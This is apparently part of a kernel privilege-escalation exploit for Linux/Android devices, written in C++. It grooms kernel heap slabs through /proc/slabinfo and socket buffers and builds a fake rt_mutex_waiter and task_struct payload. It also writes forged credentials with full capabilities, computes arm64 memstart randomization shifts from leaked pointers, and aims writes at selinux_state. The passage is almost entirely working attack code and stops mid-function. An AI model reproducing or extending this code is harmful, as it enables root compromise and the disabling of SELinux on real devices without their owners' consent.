#include "common.h"
#include "kernel/runtime_struct_offsets.h"

#include <array>
#include <string_view>
#include "route/route_policy.hpp"
#include "session/exploit_session.hpp"
#include "support/native_resource.hpp"
#include "kernel/target.h"
#include "kernelsnitch/kernelsnitch.h"

/* Session aliases kept from the preprocessor era: the attack statements were
 * written with these short names, and references preserve every call site
 * without the macro. */
namespace {
    auto &ks = lsprivilege::session::g_exploit_session.heap.snitch;
    auto &mm_objs_per_slab = lsprivilege::session::g_exploit_session.heap.mm_objs_per_slab;
    auto &prepare_ctx = lsprivilege::session::g_exploit_session.heap.prepare;
    auto &spray_ctx = lsprivilege::session::g_exploit_session.heap.spray;
    auto &pre_ctx = lsprivilege::session::g_exploit_session.heap.pre;
    auto &post_ctx = lsprivilege::session::g_exploit_session.heap.post;
    auto &child_leak = lsprivilege::session::g_exploit_session.heap.leak_child;

    /* The skb buffer is reallocated on every prepare pass, so the pointer is
     * read at each use instead of being bound once. */
    unsigned char *skb_buf() {
        return lsprivilege::session::g_exploit_session.heap.skb_buffer.get();
    }
} // namespace

namespace lsprivilege::support {
    static const profile::kernel_offsets *profile_values(void) {
        return session::g_exploit_session.profile.values();
    }

    static long long ms_since(const struct timespec *t0) {
        return static_cast<long long>(runtime_time::runtime_elapsed_ms(t0));
    }

    /* Persist stage-boundary diagnostics before a kernel panic or filesystem
     * rollback can discard buffered lines. Unsupported fsync targets are ignored. */
    void log_sync(void) {
        fflush(stdout);
        (void) fsync(STDOUT_FILENO);
    }

    [[noreturn]] void fail_stop_dirty_race(const char *reason,
                                           int32_t error_number) noexcept {
        pr_error("terminal dirty race: %s errno=%d; stopping native process\n",
                 reason ? reason : "unknown", error_number);
        log_sync();
        syscall(SYS_exit_group, 70);
        __builtin_unreachable();
    }

    void read_first_line(const char *path, char *buf, size_t len) {
        if (!len) {
            return;
        }
        snprintf(buf, len, "unreadable");
        support::UniqueFd fd(open(path, O_RDONLY | O_CLOEXEC));
        if (!fd.valid()) {
            return;
        }
        const ssize_t n = read(fd.get(), buf, len - 1);
        const int32_t saved_errno = errno;
        fd.reset();
        if (n <= 0) {
            errno = saved_errno;
            snprintf(buf, len, "unreadable");
            return;
        }
        buf[n] = 0;
        buf[strcspn(buf, "\r\n")] = 0;
    }

    void log_startup_context(void) {
        std::array < char, 256 > attr{};
        std::array < char, 32 > enforce{};
        std::array < char, 4096 > status{};
        std::array < char, 160 > limits{};
        snprintf(limits.data(), limits.size(),
                 "NoNewPrivs=? Seccomp=? Seccomp_filters=?");
        read_first_line("/proc/self/attr/current", attr.data(), attr.size());
        read_first_line("/sys/fs/selinux/enforce", enforce.data(), enforce.size());
        support::UniqueFd fd(open("/proc/self/status", O_RDONLY | O_CLOEXEC));
        if (fd.valid()) {
            const ssize_t n = read(fd.get(), status.data(), status.size() - 1);
            if (n > 0) {
                status[static_cast<size_t>(n)] = 0;
                const std::array<const char *, 3> names = {
                    "NoNewPrivs:", "Seccomp:", "Seccomp_filters:"
                };
                std::array < std::array < char, 32 >, 3 > values = {
                    {
                        std::array < char, 32 >{"?"},
                        std::array < char, 32 >{"?"},
                        std::array < char, 32 >{"?"},
                    }
                };
                const std::string_view status_view(status.data(), static_cast<size_t>(n));
                for (size_t i = 0; i < names.size(); i++) {
                    const size_t at = status_view.find(names[i]);
                    if (at == std::string_view::npos) continue;
                    std::string_view rest =
                            status_view.substr(at + strlen(names[i]));
                    const size_t first = rest.find_first_not_of("\t ");
                    if (first == std::string_view::npos) {
                        values[i][0] = 0;
                        continue;
                    }
                    rest.remove_prefix(first);
                    size_t len = rest.find_first_of("\r\n");
                    if (len == std::string_view::npos) len = rest.size();
                    if (len >= values[i].size()) {
                        len = values[i].size() - 1;
                    }
                    memcpy(values[i].data(), rest.data(), len);
                    values[i][len] = 0;
                }
                snprintf(limits.data(), limits.size(), "NoNewPrivs=%s Seccomp=%s "
                         "Seccomp_filters=%s", values[0].data(), values[1].data(),
                         values[2].data());
            }
        }
        struct timespec boot;
        SYSCHK(clock_gettime(CLOCK_BOOTTIME, &boot));
        double boot_ms =
                static_cast<double>(boot.tv_sec) * 1000.0 + static_cast<double>(boot.tv_nsec) / 1e6;
        pr_success("startup context pid=%d uid=%u euid=%u gid=%u egid=%u "
                   "boot_ms=%.0f attr=%s enforce=%s\n",
                   getpid(), getuid(), geteuid(), getgid(), getegid(), boot_ms,
                   attr.data(), enforce.data());
        pr_success("startup limits pid=%d %s\n", getpid(), limits.data());
        pr_success("build config pid=%d label=%s slide=pselect main=pselect\n",
                   getpid(), kernel::BUILD_VARIANT_LABEL);
        pr_success("p0 profile pid=%d phys_offset=%016llx kernel_phys_load=%016llx "
                   "delta=%016llx slide_logger=%016llx bootid_data=%016llx "
                   "init_task=%016llx root_tg=%016llx sysctl_bootid=%016llx\n",
                   getpid(), (unsigned long long) session::g_exploit_session.addresses.phys_offset,
                   (unsigned long long) session::g_exploit_session.addresses.phys_load(),
                   (unsigned long long) (session::g_exploit_session.addresses.phys_load() -
                                         session::g_exploit_session.addresses.phys_offset),
                   (unsigned long long) lsprivilege::profile::slide_nfulnl_logger(),
                   (unsigned long long) lsprivilege::profile::slide_random_boot_id_data(),
                   (unsigned long long) lsprivilege::profile::slide_init_task(),
                   (unsigned long long) lsprivilege::profile::slide_root_task_group(),
                   (unsigned long long) lsprivilege::profile::slide_sysctl_bootid());
    }

    void disable_rseq_for_thread(void) {
        return;
    }

    long futex_op(uint32_t *uaddr, int32_t op, uint32_t val,
                  const void *timeout_or_value, uint32_t *uaddr2,
                  uint32_t val3) {
        return syscall(SYS_futex, uaddr, op, val, timeout_or_value, uaddr2, val3);
    }

    long sched_setattr_tid(int32_t tid, int32_t nice_value) {
        kernel::local_sched_attr attr;
        memset(&attr, 0, sizeof(attr));
        attr.size = sizeof(attr);
        attr.sched_policy = 3; /* SCHED_BATCH — nice change triggers PI walk (pi=true) */
        attr.sched_nice = nice_value;
        errno = 0;
        long ret = syscall(274, tid, &attr, 0);
        if (ret != 0) {
            pr_error("sched_setattr(%d,BATCH,nice=%d) ret=%ld errno=%d\n", tid, nice_value, ret, errno);
        }
        return ret;
    }

    void init_p0_profile(void) {
        pr_info("p0 kernel_phys_load=%016llx delta=%016llx\n",
                (unsigned long long) session::g_exploit_session.addresses.phys_load(),
                (unsigned long long) (session::g_exploit_session.addresses.phys_load() -
                                      session::g_exploit_session.addresses.phys_offset));
    }

    void put64(unsigned char *p, size_t off, uint64_t value) {
        memcpy(p + off, &value, sizeof(value));
    }

    void put32(unsigned char *p, size_t off, uint32_t value) {
        memcpy(p + off, &value, sizeof(value));
    }

    static int32_t fill_profile_cred_copy(unsigned char *p, size_t off) {
        const profile::kernel_offsets *v = profile_values();
        if (!v || !v->credential.copy_size || v->credential.copy_size > kernel::ORDER3_SIZE ||
            v->credential.usage_offset + sizeof(uint32_t) > v->credential.copy_size ||
            v->credential.caps_offset + v->credential.caps_count * sizeof(uint64_t) >
            v->credential.copy_size) {
            pr_error("credential copy profile is incomplete\n");
            return 0;
        }
        unsigned char *c = p + off;
        memset(c, 0, v->credential.copy_size);
        put32(c, v->credential.usage_offset, v->credential.usage_value);
        for (uint32_t i = 0; i < v->credential.caps_count; i++) {
            put64(c, v->credential.caps_offset + i * sizeof(uint64_t), v->credential.caps_value);
        }

        const std::array<uint32_t, 4> ref_offsets = {
            v->credential.ref0_offset, v->credential.ref1_offset,
            v->credential.ref2_offset, v->credential.ref3_offset,
        };
        const std::array<uint64_t, 4> ref_images = {
            v->credential.ref0_image, v->credential.ref1_image,
            v->credential.ref2_image, v->credential.ref3_image,
        };
        if (v->credential.ref_count > ref_offsets.size()) {
            pr_error("credential reference count %u exceeds the %zu slots\n",
                     v->credential.ref_count, ref_offsets.size());
            return 0;
        }
        for (size_t i = 0; i < v->credential.ref_count; i++) {
            if (ref_offsets[i] + sizeof(uint64_t) > v->credential.copy_size) {
                pr_error("credential reference %zu exceeds configured copy size\n", i);
                return 0;
            }
            put64(c, ref_offsets[i],
                  session::g_exploit_session.addresses.data_alias(ref_images[i]));
        }
        return 1;
    }

    /* Close all inherited descriptors in a freshly forked child.  The parent
     * keeps its own memfd references to pin each mm_struct; children forked
     * later must not inherit earlier memfds, otherwise the parent's close()
     * in the drain loop drops only one reference and mem_release() never runs. */
    static void close_inherited_fds(void) noexcept {
        struct rlimit rl{};
        long limit = 4096;
        if (getrlimit(RLIMIT_NOFILE, &rl) == 0 && rl.rlim_cur != RLIM_INFINITY &&
            rl.rlim_cur > 3 && rl.rlim_cur <= 1048576) {
            limit = static_cast<long>(rl.rlim_cur);
        }
        for (long fd = 3; fd < limit; fd++) {
            (void) close(static_cast<int>(fd));
        }
    }

    pid_t clone_child(void) {
        pid_t child = static_cast<pid_t>(SYSCHK(syscall(SYS_clone, SIGCHLD, nullptr, nullptr, nullptr, 0)));
        if (child == 0) {
            SYSCHK(prctl(PR_SET_PDEATHSIG, SIGKILL));
            if (getppid() == 1) {
                _exit(0);
            }
            close_inherited_fds();
            kernel::pin_to_core(static_cast<size_t>(config::runtime_config_snapshot().main_cpu));
            for (;;) {
                pause();
            }
        }
        return child;
    }

    pid_t clone_leak_child(void) {
        pid_t child = static_cast<pid_t>(SYSCHK(syscall(SYS_clone, SIGCHLD, nullptr, nullptr, nullptr, 0)));
        if (child == 0) {
            close_inherited_fds();
            lsprivilege::kernelsnitch::context_find_collisions(ks);
            exit(0);
        }
        return child;
    }

    int32_t open_memfd(pid_t child) {
        std::array < char, 64 > path{};
        snprintf(path.data(), path.size(), "/proc/%d/mem", child);
        return SYSCHK(open(path.data(), O_RDONLY));
    }

    void kill_child(pid_t child) {
        if (child <= 0) {
            return;
        }
        SYSCHK(kill(child, SIGKILL));
        SYSCHK(waitpid(child, nullptr, 0));
    }

    void close_reclaim_sockets(void) {
        session::g_exploit_session.heap.current.destroy();
    }

    int32_t quarantine_reclaim_sockets(void) {
        return session::g_exploit_session.heap.current.move_to(session::g_exploit_session.heap.quarantine,
                                                               memory::PayloadPageState::Quarantined);
    }

    void release_quarantined_reclaim_sockets(void) {
        session::g_exploit_session.heap.quarantine.destroy();
    }

    Status stash_prebuilt_page(void) {
        return session::g_exploit_session.heap.current.move_to(session::g_exploit_session.heap.prebuilt,
                                                               memory::PayloadPageState::Prebuilt);
    }

    Status activate_prebuilt_page(void) {
        if (!session::g_exploit_session.heap.prebuilt.has_reclaim()) return false;
        close_reclaim_sockets();
        return session::g_exploit_session.heap.prebuilt.move_to(session::g_exploit_session.heap.current,
                                                                memory::PayloadPageState::Current);
    }

    void discard_prebuilt_page(void) {
        session::g_exploit_session.heap.prebuilt.destroy();
    }

    void cleanup_page_prepare_state(void) {
        memory::close_ctx_memfds(&prepare_ctx);
        memory::close_ctx_memfds(&spray_ctx);
        memory::close_ctx_memfds(&pre_ctx);
        memory::close_ctx_memfds(&post_ctx);
        if (session::g_exploit_session.heap.leak_memfd.get() > 0) {
            session::g_exploit_session.heap.leak_memfd.reset();
        }
        memory::free_ctx_storage(&prepare_ctx);
        memory::free_ctx_storage(&spray_ctx);
        memory::free_ctx_storage(&pre_ctx);
        memory::free_ctx_storage(&post_ctx);
        session::g_exploit_session.heap.skb_buffer.reset();
    }

    int32_t clone_memfd(void) {
        pid_t child = clone_child();
        int32_t fd = open_memfd(child);
        kill_child(child);
        return fd;
    }

    void prepare_ctxs(void) {
        prepare_ctx.childs.assign(48 * mm_objs_per_slab, 0);
        prepare_ctx.memfds.assign(48 * mm_objs_per_slab, 0);

        spray_ctx.childs.assign((1 + kernel::MM_PARTIALS) * mm_objs_per_slab, 0);
        spray_ctx.memfds.assign((1 + kernel::MM_PARTIALS) * mm_objs_per_slab, 0);

        pre_ctx.childs.assign(mm_objs_per_slab - 1, 0);
        pre_ctx.memfds.assign(mm_objs_per_slab - 1, 0);

        post_ctx.childs.assign(mm_objs_per_slab, 0);
        post_ctx.memfds.assign(mm_objs_per_slab, 0);
    }

    int32_t prepare_skb_payload(uintptr_t base, const memory::WriteRequest *request) {
        /* W1 on 4.14: the request was built from data_alias() before the
         * memstart shift was derived from the leaked mm_struct.  Resolve the
         * stale alias here so the payload's parent/left targets land on the
         * real selinux_state for this boot instead of the k=1 address. */
        memory::WriteRequest resolved_request = *request;
        const bool had_pre_shift_alias = resolved_request.pre_shift_alias;
        if (resolved_request.pre_shift_alias) {
            resolved_request.target +=
                    session::g_exploit_session.addresses.direct_map_shift;
            resolved_request.pre_shift_alias = false;
        }
        request = &resolved_request;
        pr_info("[memstart] prepare shift check: k=%u shift=0x%zx target=0x%zx mode=%d pre_shift_alias=%d\n",
                session::g_exploit_session.addresses.memstart_k,
                session::g_exploit_session.addresses.direct_map_shift, request->target,
                static_cast<int>(request->mode), had_pre_shift_alias ? 1 : 0);
        memset(skb_buf(), 0, kernel::SKB_SEND_SIZE);

        const bool tcp_layout = route::route_capability(
            session::g_exploit_session.profile,
            [](auto policy) { return std::decay_t<decltype(policy)>::tcp_payload_layout; });
        const profile::kernel_offsets *v = profile_values();
        const bool legacy_414_skb = !tcp_layout && v && v->meta.kernel_major == 4;
        long long payload_delta = (tcp_layout || legacy_414_skb) ? 0 : kernel::SKB_DATA_DELTA;
        size_t chunk_bias = tcp_layout ? 0xe80 : static_cast<size_t>(kernel::SKB_FRAG_BIAS);
        size_t fake_task_off = tcp_layout ? kernel::TCP_FAKE_TASK_OFF : static_cast<size_t>(kernel::FAKE_TASK_OFF);

        uintptr_t payload_base = base + static_cast<uintptr_t>(payload_delta);

        (session::g_exploit_session.heap.current.fake_lock) = payload_base + kernel::LOCK_OFF;
        (session::g_exploit_session.heap.current.fake_w0) = payload_base + kernel::W0_OFF;
        (session::g_exploit_session.heap.current.fake_task) = payload_base + fake_task_off;
        uintptr_t default_fops = payload_base + kernel::FOPS_TABLE_OFF;
        uintptr_t credential_fops =
                payload_base + (tcp_layout ? kernel::TCP_CRED_COPY_OFF : kernel::CRED_COPY_OFF);
        memory::PayloadWriteLayout write_layout = payload_write_layout(
            request, base, default_fops, credential_fops,
            session::g_exploit_session.addresses.
            data_alias(session::g_exploit_session.addresses.init_cred_image_addr()));
        (session::g_exploit_session.heap.current.fake_parent) = write_layout.parent;
        (session::g_exploit_session.heap.current.fake_right) = write_layout.right;
        (session::g_exploit_session.heap.current.fake_left) = write_layout.left;
        (session::g_exploit_session.heap.current.fake_fops) = write_layout.fops;

        uintptr_t write_pc = (session::g_exploit_session.heap.current.fake_parent);
        uintptr_t write_right = (session::g_exploit_session.heap.current.fake_right);
        uintptr_t write_left = (session::g_exploit_session.heap.current.fake_left);
        /* Direct-map aliases (data_addr) resolve to the same physical pages and are
         * dereferenceable on every SoC — the tcp route already uses lsprivilege::profile::slide_init_task()
         * the same way for the on-stack waiter (upstream U01-D). */
        uint64_t waiter_task = lsprivilege::profile::slide_init_task();
        uint64_t task_group = lsprivilege::profile::slide_root_task_group();
        uint64_t pi_top_task = lsprivilege::profile::slide_init_task();

        int32_t compact = session::g_exploit_session.profile.has_compact_waiter();

        for (size_t chunk = 0; chunk < kernel::SKB_SEND_SIZE; chunk += kernel::ORDER3_SIZE) {
            /* 4.14 unix_stream_sendmsg splits a 64 KiB send into an skb whose linear
             * head is 0xec0 bytes and whose order-3 frag receives skb_buf[0xec0,
             * 0x8ec0), then a second skb whose order-3 frag receives skb_buf[0x9000,
             * 0x10000).  Map the payload to the start of either frag page. */
            size_t page_bias = chunk_bias;
            if (legacy_414_skb) {
                page_bias = (chunk == 0) ? kernel::SKB_414_FIRST_FRAG_BIAS
                                         : kernel::SKB_414_SECOND_FRAG_BIAS;
            }
            unsigned char *p = skb_buf() + chunk + page_bias;

            put32(p, kernel::LOCK_OFF + 0x00, 0);
            put64(p, kernel::LOCK_OFF + 0x08, (session::g_exploit_session.heap.current.fake_w0));
            put64(p, kernel::LOCK_OFF + 0x10, (session::g_exploit_session.heap.current.fake_w0));
            put64(p, kernel::LOCK_OFF + 0x18, (session::g_exploit_session.heap.current.fake_task) | 1);

            if (compact) {
                /* Words ride the erase relink: pc = value, rb_left = dest,
                 * rb_right = 0 or the one-child arm also clobbers *(value) with
                 * dest-8. Value 0 uses pc = dest-8 (stores 0 at *dest); pc = 0
                 * would leave the node parentless for enqueue_pi to trash
                 * fake_task. prio > 120 gates this erase. The relink's second
                 * write lands in *(value+8): cred image on W2, page rb_root at 0. */
                put64(p, kernel::W0_OFF + 0x00, 1); /* tree_entry.rb_parent_color */
                put64(p, kernel::W0_OFF + 0x08, 0); /* tree_entry.rb_right */
                put64(p, kernel::W0_OFF + 0x10, 0); /* tree_entry.rb_left */
                (void) encode_compact_waiter(
                    {
                        reinterpret_cast<std::byte *>(p + kernel::W0_OFF),
                        memory::kCompactWaiterBytes
                    },
                    *request, write_layout);
                put64(p, kernel::W0_OFF + 0x30, waiter_task); /* task */
                put64(p, kernel::W0_OFF + 0x38, (session::g_exploit_session.heap.current.fake_lock)); /* lock */
                if (legacy_414_skb) {
                    /* 4.14 struct rt_mutex_waiter: tree_entry 0x00, pi_tree_entry
                     * 0x18, task 0x30, lock 0x38, int prio 0x40, u64 deadline
                     * 0x48; size 0x50 (no wake_state / ww_ctx).  The prio must
                     * sit at 0x40 or the ghost (prio 120) never wins the
                     * leftmost comparison against this waiter. */
                    put32(p, kernel::W0_OFF + 0x40, kernel::FAKE_WAITER_PRIO); /* prio */
                    put64(p, kernel::W0_OFF + 0x48, 0); /* deadline */
                } else {
                    put32(p, kernel::W0_OFF + 0x40, 0); /* wake_state */
                    put32(p, kernel::W0_OFF + 0x44, kernel::FAKE_WAITER_PRIO); /* prio */
                    put64(p, kernel::W0_OFF + 0x48, 0); /* deadline */
                    put64(p, kernel::W0_OFF + 0x50, 0); /* ww_ctx */
                }
            } else {
                /* 6.6 rt_mutex_waiter with rb_node tree/pi_tree */
                put64(p, kernel::W0_OFF + 0x00, 1);
                put64(p, kernel::W0_OFF + 0x08, 0);
                put64(p, kernel::W0_OFF + 0x10, 0);
                put32(p, kernel::W0_OFF + kernel::FAKE_WAITER_TREE_PRIO_OFF, kernel::FAKE_WAITER_PRIO);
                put64(p, kernel::W0_OFF + kernel::FAKE_WAITER_TREE_DEADLINE_OFF, 0);
                put64(p, kernel::W0_OFF + kernel::FAKE_WAITER_PI_TREE_ENTRY_OFF + 0x00, write_pc);
                put64(p, kernel::W0_OFF + kernel::FAKE_WAITER_PI_TREE_ENTRY_OFF + 0x08, write_right);
                put64(p, kernel::W0_OFF + kernel::FAKE_WAITER_PI_TREE_ENTRY_OFF + 0x10, write_left);
                put32(p, kernel::W0_OFF + kernel::FAKE_WAITER_PI_TREE_PRIO_OFF, kernel::FAKE_WAITER_PRIO);
                put64(p, kernel::W0_OFF + kernel::FAKE_WAITER_PI_TREE_DEADLINE_OFF, 0);
                put64(p, kernel::W0_OFF + kernel::FAKE_WAITER_TASK_OFF, waiter_task);
                put64(p, kernel::W0_OFF + kernel::FAKE_WAITER_LOCK_OFF,
                      (session::g_exploit_session.heap.current.fake_lock));
                put32(p, kernel::W0_OFF + kernel::FAKE_WAITER_WAKE_STATE_OFF, 0);
                put64(p, kernel::W0_OFF + kernel::FAKE_WAITER_WW_CTX_OFF, 0);
            }

            /* Use runtime offsets for 6.1 compact; target.h constants for 6.6. */
            uint32_t ft_prio_off = compact
                                       ? v->task.prio
                                       : lsprivilege::profile::fake_task_prio_off();
            uint32_t ft_nprio_off = compact
                                        ? v->task.normal_prio
                                        : lsprivilege::profile::fake_task_normal_prio_off();
            uint32_t ft_tg_off = compact
                                     ? v->task.sched_task_group
                                     : lsprivilege::profile::fake_task_task_group_off();
            uint32_t ft_pi_lock_off = compact
                                          ? v->task.pi_lock
                                          : lsprivilege::profile::fake_task_pi_lock_off();
            uint32_t ft_pi_wait_off = compact
                                          ? v->task.pi_waiters
                                          : lsprivilege::profile::fake_task_pi_waiters_off();
            uint32_t ft_pi_top_off = compact
                                         ? v->task.pi_top_task
                                         : lsprivilege::profile::fake_task_pi_top_task_off();
            uint32_t ft_pi_blocked_off = compact
                                             ? v->task.pi_blocked_on
                                             : lsprivilege::profile::fake_task_pi_blocked_on_off();

            /* 4.14 task_struct: stack@0x40, usage@0x48 (not 0x40); writing 0x40
             * clobbers stack and leaves usage 0, so get/put_task_struct on the
             * fake task would free it. Use the 4.14 usage offset. */
            const uint32_t ft_usage_off =
                legacy_414_skb ? 0x48u : static_cast<uint32_t>(kernel::FAKE_TASK_USAGE_OFF);
            put32(p, fake_task_off + ft_usage_off, 0x100);
            put32(p, fake_task_off + ft_prio_off, kernel::FAKE_TASK_PRIO);
            put32(p, fake_task_off + ft_nprio_off, kernel::FAKE_TASK_PRIO);
            put32(p, fake_task_off + ft_pi_lock_off, 0);
            /* Empty PI waiters avoid tree rebalancing during reinsertion. */
            put64(p, fake_task_off + ft_pi_wait_off, 0);
            put64(p, fake_task_off + ft_pi_wait_off + 0x08, 0);
            put64(p, fake_task_off + ft_tg_off, task_group);
            put64(p, fake_task_off + ft_pi_top_off, pi_top_task);
            put64(p, fake_task_off + ft_pi_blocked_off, 0);

            put64(p, kernel::RIGHT_OFF + 0x00, (session::g_exploit_session.heap.current.fake_parent));
            put64(p, kernel::RIGHT_OFF + 0x08, 0);
            put64(p, kernel::RIGHT_OFF + 0x10, 0);

            put64(p, kernel::LEFT_OFF + 0x00, (session::g_exploit_session.heap.current.fake_parent));
            put64(p, kernel::LEFT_OFF + 0x08, 0);
            put64(p, kernel::LEFT_OFF + 0x10, 0);

            if (write_layout.needs_credential_copy &&
                !fill_profile_cred_copy(p, tcp_layout ? kernel::TCP_CRED_COPY_OFF : kernel::CRED_COPY_OFF)) {
                return 0;
            }
        }
        return 1;
    }

    /* TODO(CPP07-OWNER): partial prepare failure injection still needs a
     * syscall-level fault-injection framework; the ownership refactor itself is
     * complete (CPP12h). Completion: add the framework, cover the early-exit
     * paths, then delete this comment and the residual row. */
    /* ---- mm_struct slab alignment -------------------------------------
     * The SLUB choreography below assumes the 576-object allocation run
     * spans consecutive fresh order-3 slabs (object j in slab j/36, leak
     * child at slot 35 of slab 15). At boot the per-CPU mm cache can hand
     * out a partially used slab first, shifting every index. /proc/slabinfo
     * is readable in our uid, so fork one child at a time and watch the
     * global mm_struct slab count: an increase means the fork that just
     * happened created a brand-new slab and got its slot 0. Keep forking
     * until one fresh slab is filled exactly (bill of 36: the bump fork +
     * 35 non-bump forks); the next allocation then starts the next fresh
     * slab at slot 0. */
    static long read_mm_slab_info(long *num_slabs_out) {
        FILE *f = fopen("/proc/slabinfo", "r");
        if (!f) {
            return -1;
        }
        char line[512];
        long nobj = -1;
        long nslabs = -1;
        while (fgets(line, sizeof(line), f)) {
            if (strncmp(line, "mm_struct ", 10) != 0) {
                continue;
            }
            char name[32];
            long active = 0, obj = 0, osz = 0, ops = 0, pps = 0;
            if (sscanf(line, "%31s %ld %ld %ld %ld %ld", name, &active, &obj, &osz, &ops, &pps) >= 6) {
                nobj = obj;
            }
            const char *sd = strstr(line, "slabdata");
            if (sd) {
                long aslabs = 0, nsl = 0;
                if (sscanf(sd, "slabdata %ld %ld", &aslabs, &nsl) >= 2) {
                    nslabs = nsl;
                }
            }
            break;
        }
        fclose(f);
        if (num_slabs_out) {
            *num_slabs_out = nslabs;
        }
        return nobj;
    }

    static void align_mm_cache_boundary(void) {
        long ns = -1;
        long prev_objs = read_mm_slab_info(&ns);
        if (prev_objs < 0 || ns < 0) {
            pr_warning("mm_align: /proc/slabinfo unreadable; skip alignment\n");
            return;
        }
        pr_info("mm_align: start objs=%ld slabs=%ld\n", prev_objs, ns);
        long prev_slabs = ns;
        int state = 0; /* 0: hunting for a fresh-slab bump, 1: filling it */
        int filled = 0;
        for (int i = 0; i < 1500; i++) {
            pid_t child = clone_child();
            if (child <= 0) {
                pr_warning("mm_align: clone failed at fork %d\n", i);
                return;
            }
            long objs = read_mm_slab_info(&ns);
            if (objs < 0 || ns < 0) {
                pr_warning("mm_align: slabinfo read failed at fork %d\n", i);
                return;
            }
            const bool bump = ns > prev_slabs;
            prev_slabs = ns;
            if (state == 0) {
                if (bump) {
                    state = 1;
                    filled = 1;
                }
            } else {
                if (bump) {
                    filled = 1;
                } else {
                    filled++;
                }
                if (filled >= 36) {
                    pr_info("mm_align: aligned after %d forks (objs=%ld slabs=%ld)\n", i + 1, objs, ns);
                    return;
                }
            }
        }
        pr_warning("mm_align: gave up after 1500 forks\n");
    }

    /* 4.14 OPLUS multi-free-area: order-3 allocations are served from free-area
     * bucket 3 first (ajust_flc() reverses the bucket order for orders >= 3),
     * and a page released by the buddy allocator lands in a bucket selected by
     * its pfn. Keep a large number of order-3 pages queued in AF_UNIX stream
     * send buffers so the bucket-3 order-3 lists are emptied before the empty
     * mm_struct slab is released; the released slab page then becomes the
     * next order-3 block handed out by the buddy allocator. */
    void release_predrain_pages(void) {
        auto &pairs = session::g_exploit_session.heap.predrain_pairs;
        for (auto &pair : pairs) {
            for (const int32_t fd : pair) {
                if (fd >= 0) {
                    (void) close(fd);
                }
            }
        }
        pairs.clear();
    }

    static long long read_memfree_kb(void) {
        FILE *f = fopen("/proc/meminfo", "r");
        if (!f) {
            return -1;
        }
        char line[256];
        long long kb = -1;
        while (fgets(line, sizeof(line), f)) {
            if (strncmp(line, "MemFree:", 8) == 0) {
                kb = strtoll(line + 8, nullptr, 10);
                break;
            }
        }
        fclose(f);
        return kb;
    }

    /* Read-only observability: /proc/slabinfo mm_struct line and the sum of
     * nr_free_pages over all zones in /proc/zoneinfo. No behavioural change. */
    void log_mem_state(const char *tag) {
        FILE *f = fopen("/proc/slabinfo", "r");
        if (f != nullptr) {
            char line[512];
            while (fgets(line, sizeof(line), f) != nullptr) {
                if (strncmp(line, "mm_struct ", 10) == 0) {
                    long active = 0;
                    long num = 0;
                    int objsize = 0;
                    int obj_per_slab = 0;
                    int pages_per_slab = 0;
                    (void) sscanf(line, "mm_struct %ld %ld %d %d %d",
                                  &active, &num, &objsize, &obj_per_slab, &pages_per_slab);
                    long active_slabs = -1;
                    long num_slabs = -1;
                    const char *sd = strstr(line, "slabdata");
                    if (sd != nullptr) {
                        (void) sscanf(sd, "slabdata %ld %ld", &active_slabs, &num_slabs);
                    }
                    pr_info("[obs] %s slabinfo mm_struct active_objs=%ld num_objs=%ld objsize=%d obj_per_slab=%d pages_per_slab=%d active_slabs=%ld num_slabs=%ld\n",
                            tag, active, num, objsize, obj_per_slab, pages_per_slab,
                            active_slabs, num_slabs);
                    break;
                }
            }
            fclose(f);
        }
        f = fopen("/proc/zoneinfo", "r");
        if (f != nullptr) {
            char line[256];
            long long free_sum = 0;
            int zones = 0;
            while (fgets(line, sizeof(line), f) != nullptr) {
                if (strstr(line, "nr_free_pages") != nullptr) {
                    long long value = 0;
                    if (sscanf(line, " nr_free_pages %lld", &value) == 1) {
                        free_sum += value;
                        zones++;
                    }
                }
            }
            fclose(f);
            pr_info("[obs] %s zoneinfo nr_free_pages_sum=%lld zones=%d\n", tag, free_sum, zones);
        }
    }

    /* Per-zone nr_free_pages (DMA / Normal / Movable) for the reclaim flood.
     * Observability only; -1 when the zone is absent or /proc/zoneinfo fails. */
    static void read_zone_free(long long *dma, long long *normal, long long *movable) {
        *dma = -1;
        *normal = -1;
        *movable = -1;
        FILE *zf = fopen("/proc/zoneinfo", "r");
        if (zf == nullptr) {
            return;
        }
        char line[256];
        int zone = -1;
        while (fgets(line, sizeof(line), zf) != nullptr) {
            char zname[32];
            if (sscanf(line, "Node %*d, zone %31s", zname) == 1) {
                if (strcmp(zname, "DMA") == 0) {
                    zone = 0;
                } else if (strcmp(zname, "Normal") == 0) {
                    zone = 1;
                } else if (strcmp(zname, "Movable") == 0) {
                    zone = 2;
                } else {
                    zone = -1;
                }
                continue;
            }
            if (zone >= 0 && strstr(line, "nr_free_pages") != nullptr) {
                long long v = 0;
                if (sscanf(line, " nr_free_pages %lld", &v) == 1) {
                    if (zone == 0) {
                        *dma = v;
                    } else if (zone == 1) {
                        *normal = v;
                    } else {
                        *movable = v;
                    }
                }
                zone = -1;
            }
        }
        fclose(zf);
    }

    /* arm64 4.14 randomizes memstart_addr at boot: memstart_addr = (1 - k) GiB
     * with k = (248 * seed) >> 16 in 0..247, so a physical page P lives at
     * PAGE_OFFSET + P + (k - 1) GiB instead of the static profile translation
     * (which assumes k = 1, memstart = 0). Once a direct-map mm_struct address
     * leaks, every candidate k whose implied physical address falls in RAM is
     * enumerated and the smallest one is chosen: if it is below the real k the
     * target resolves below memstart (unmapped) and faults without writing,
     * while equality lands exactly on the real object. */
    static void apply_memstart_shift(uintptr_t leaked) {
        auto &addresses = session::g_exploit_session.addresses;
        if (addresses.image_alias_enabled) {
            addresses.direct_map_shift = 0;
            pr_info("[memstart] image alias active; skipping candidate selection\n");
            return;
        }
        if (addresses.memstart_k_locked) {
            /* memstart_addr is fixed for the boot. The first prepare that
             * resolved k (W1, later verified permissive) locks it; W2/W3 and
             * retry prepares must reuse it: their fresh mm_struct leak can
             * shift the candidate window by a slot and silently turn the
             * same pick index into a different k (shift off by 1 GiB). */
            const uintptr_t shift = static_cast<uintptr_t>(addresses.memstart_k) << 30;
            addresses.direct_map_shift = shift;
            pr_info("[memstart] cached k=%u shift=0x%llx (locked; reusing for prepare, leaked=0x%zx selinux_target=0x%zx)\n",
                    addresses.memstart_k, static_cast<unsigned long long>(shift), leaked,
                    addresses.data_alias(lsprivilege::profile::selinux_enforcing()));
            return;
        }
        unsigned long long ram_lo = 0;
        unsigned long long ram_hi = 0;
        FILE *zf = fopen("/proc/zoneinfo", "r");
        if (zf != nullptr) {
            char zline[256];
            unsigned long long spanned = 0;
            bool have_span = false;
            while (fgets(zline, sizeof(zline), zf) != nullptr) {
                unsigned long long v = 0;
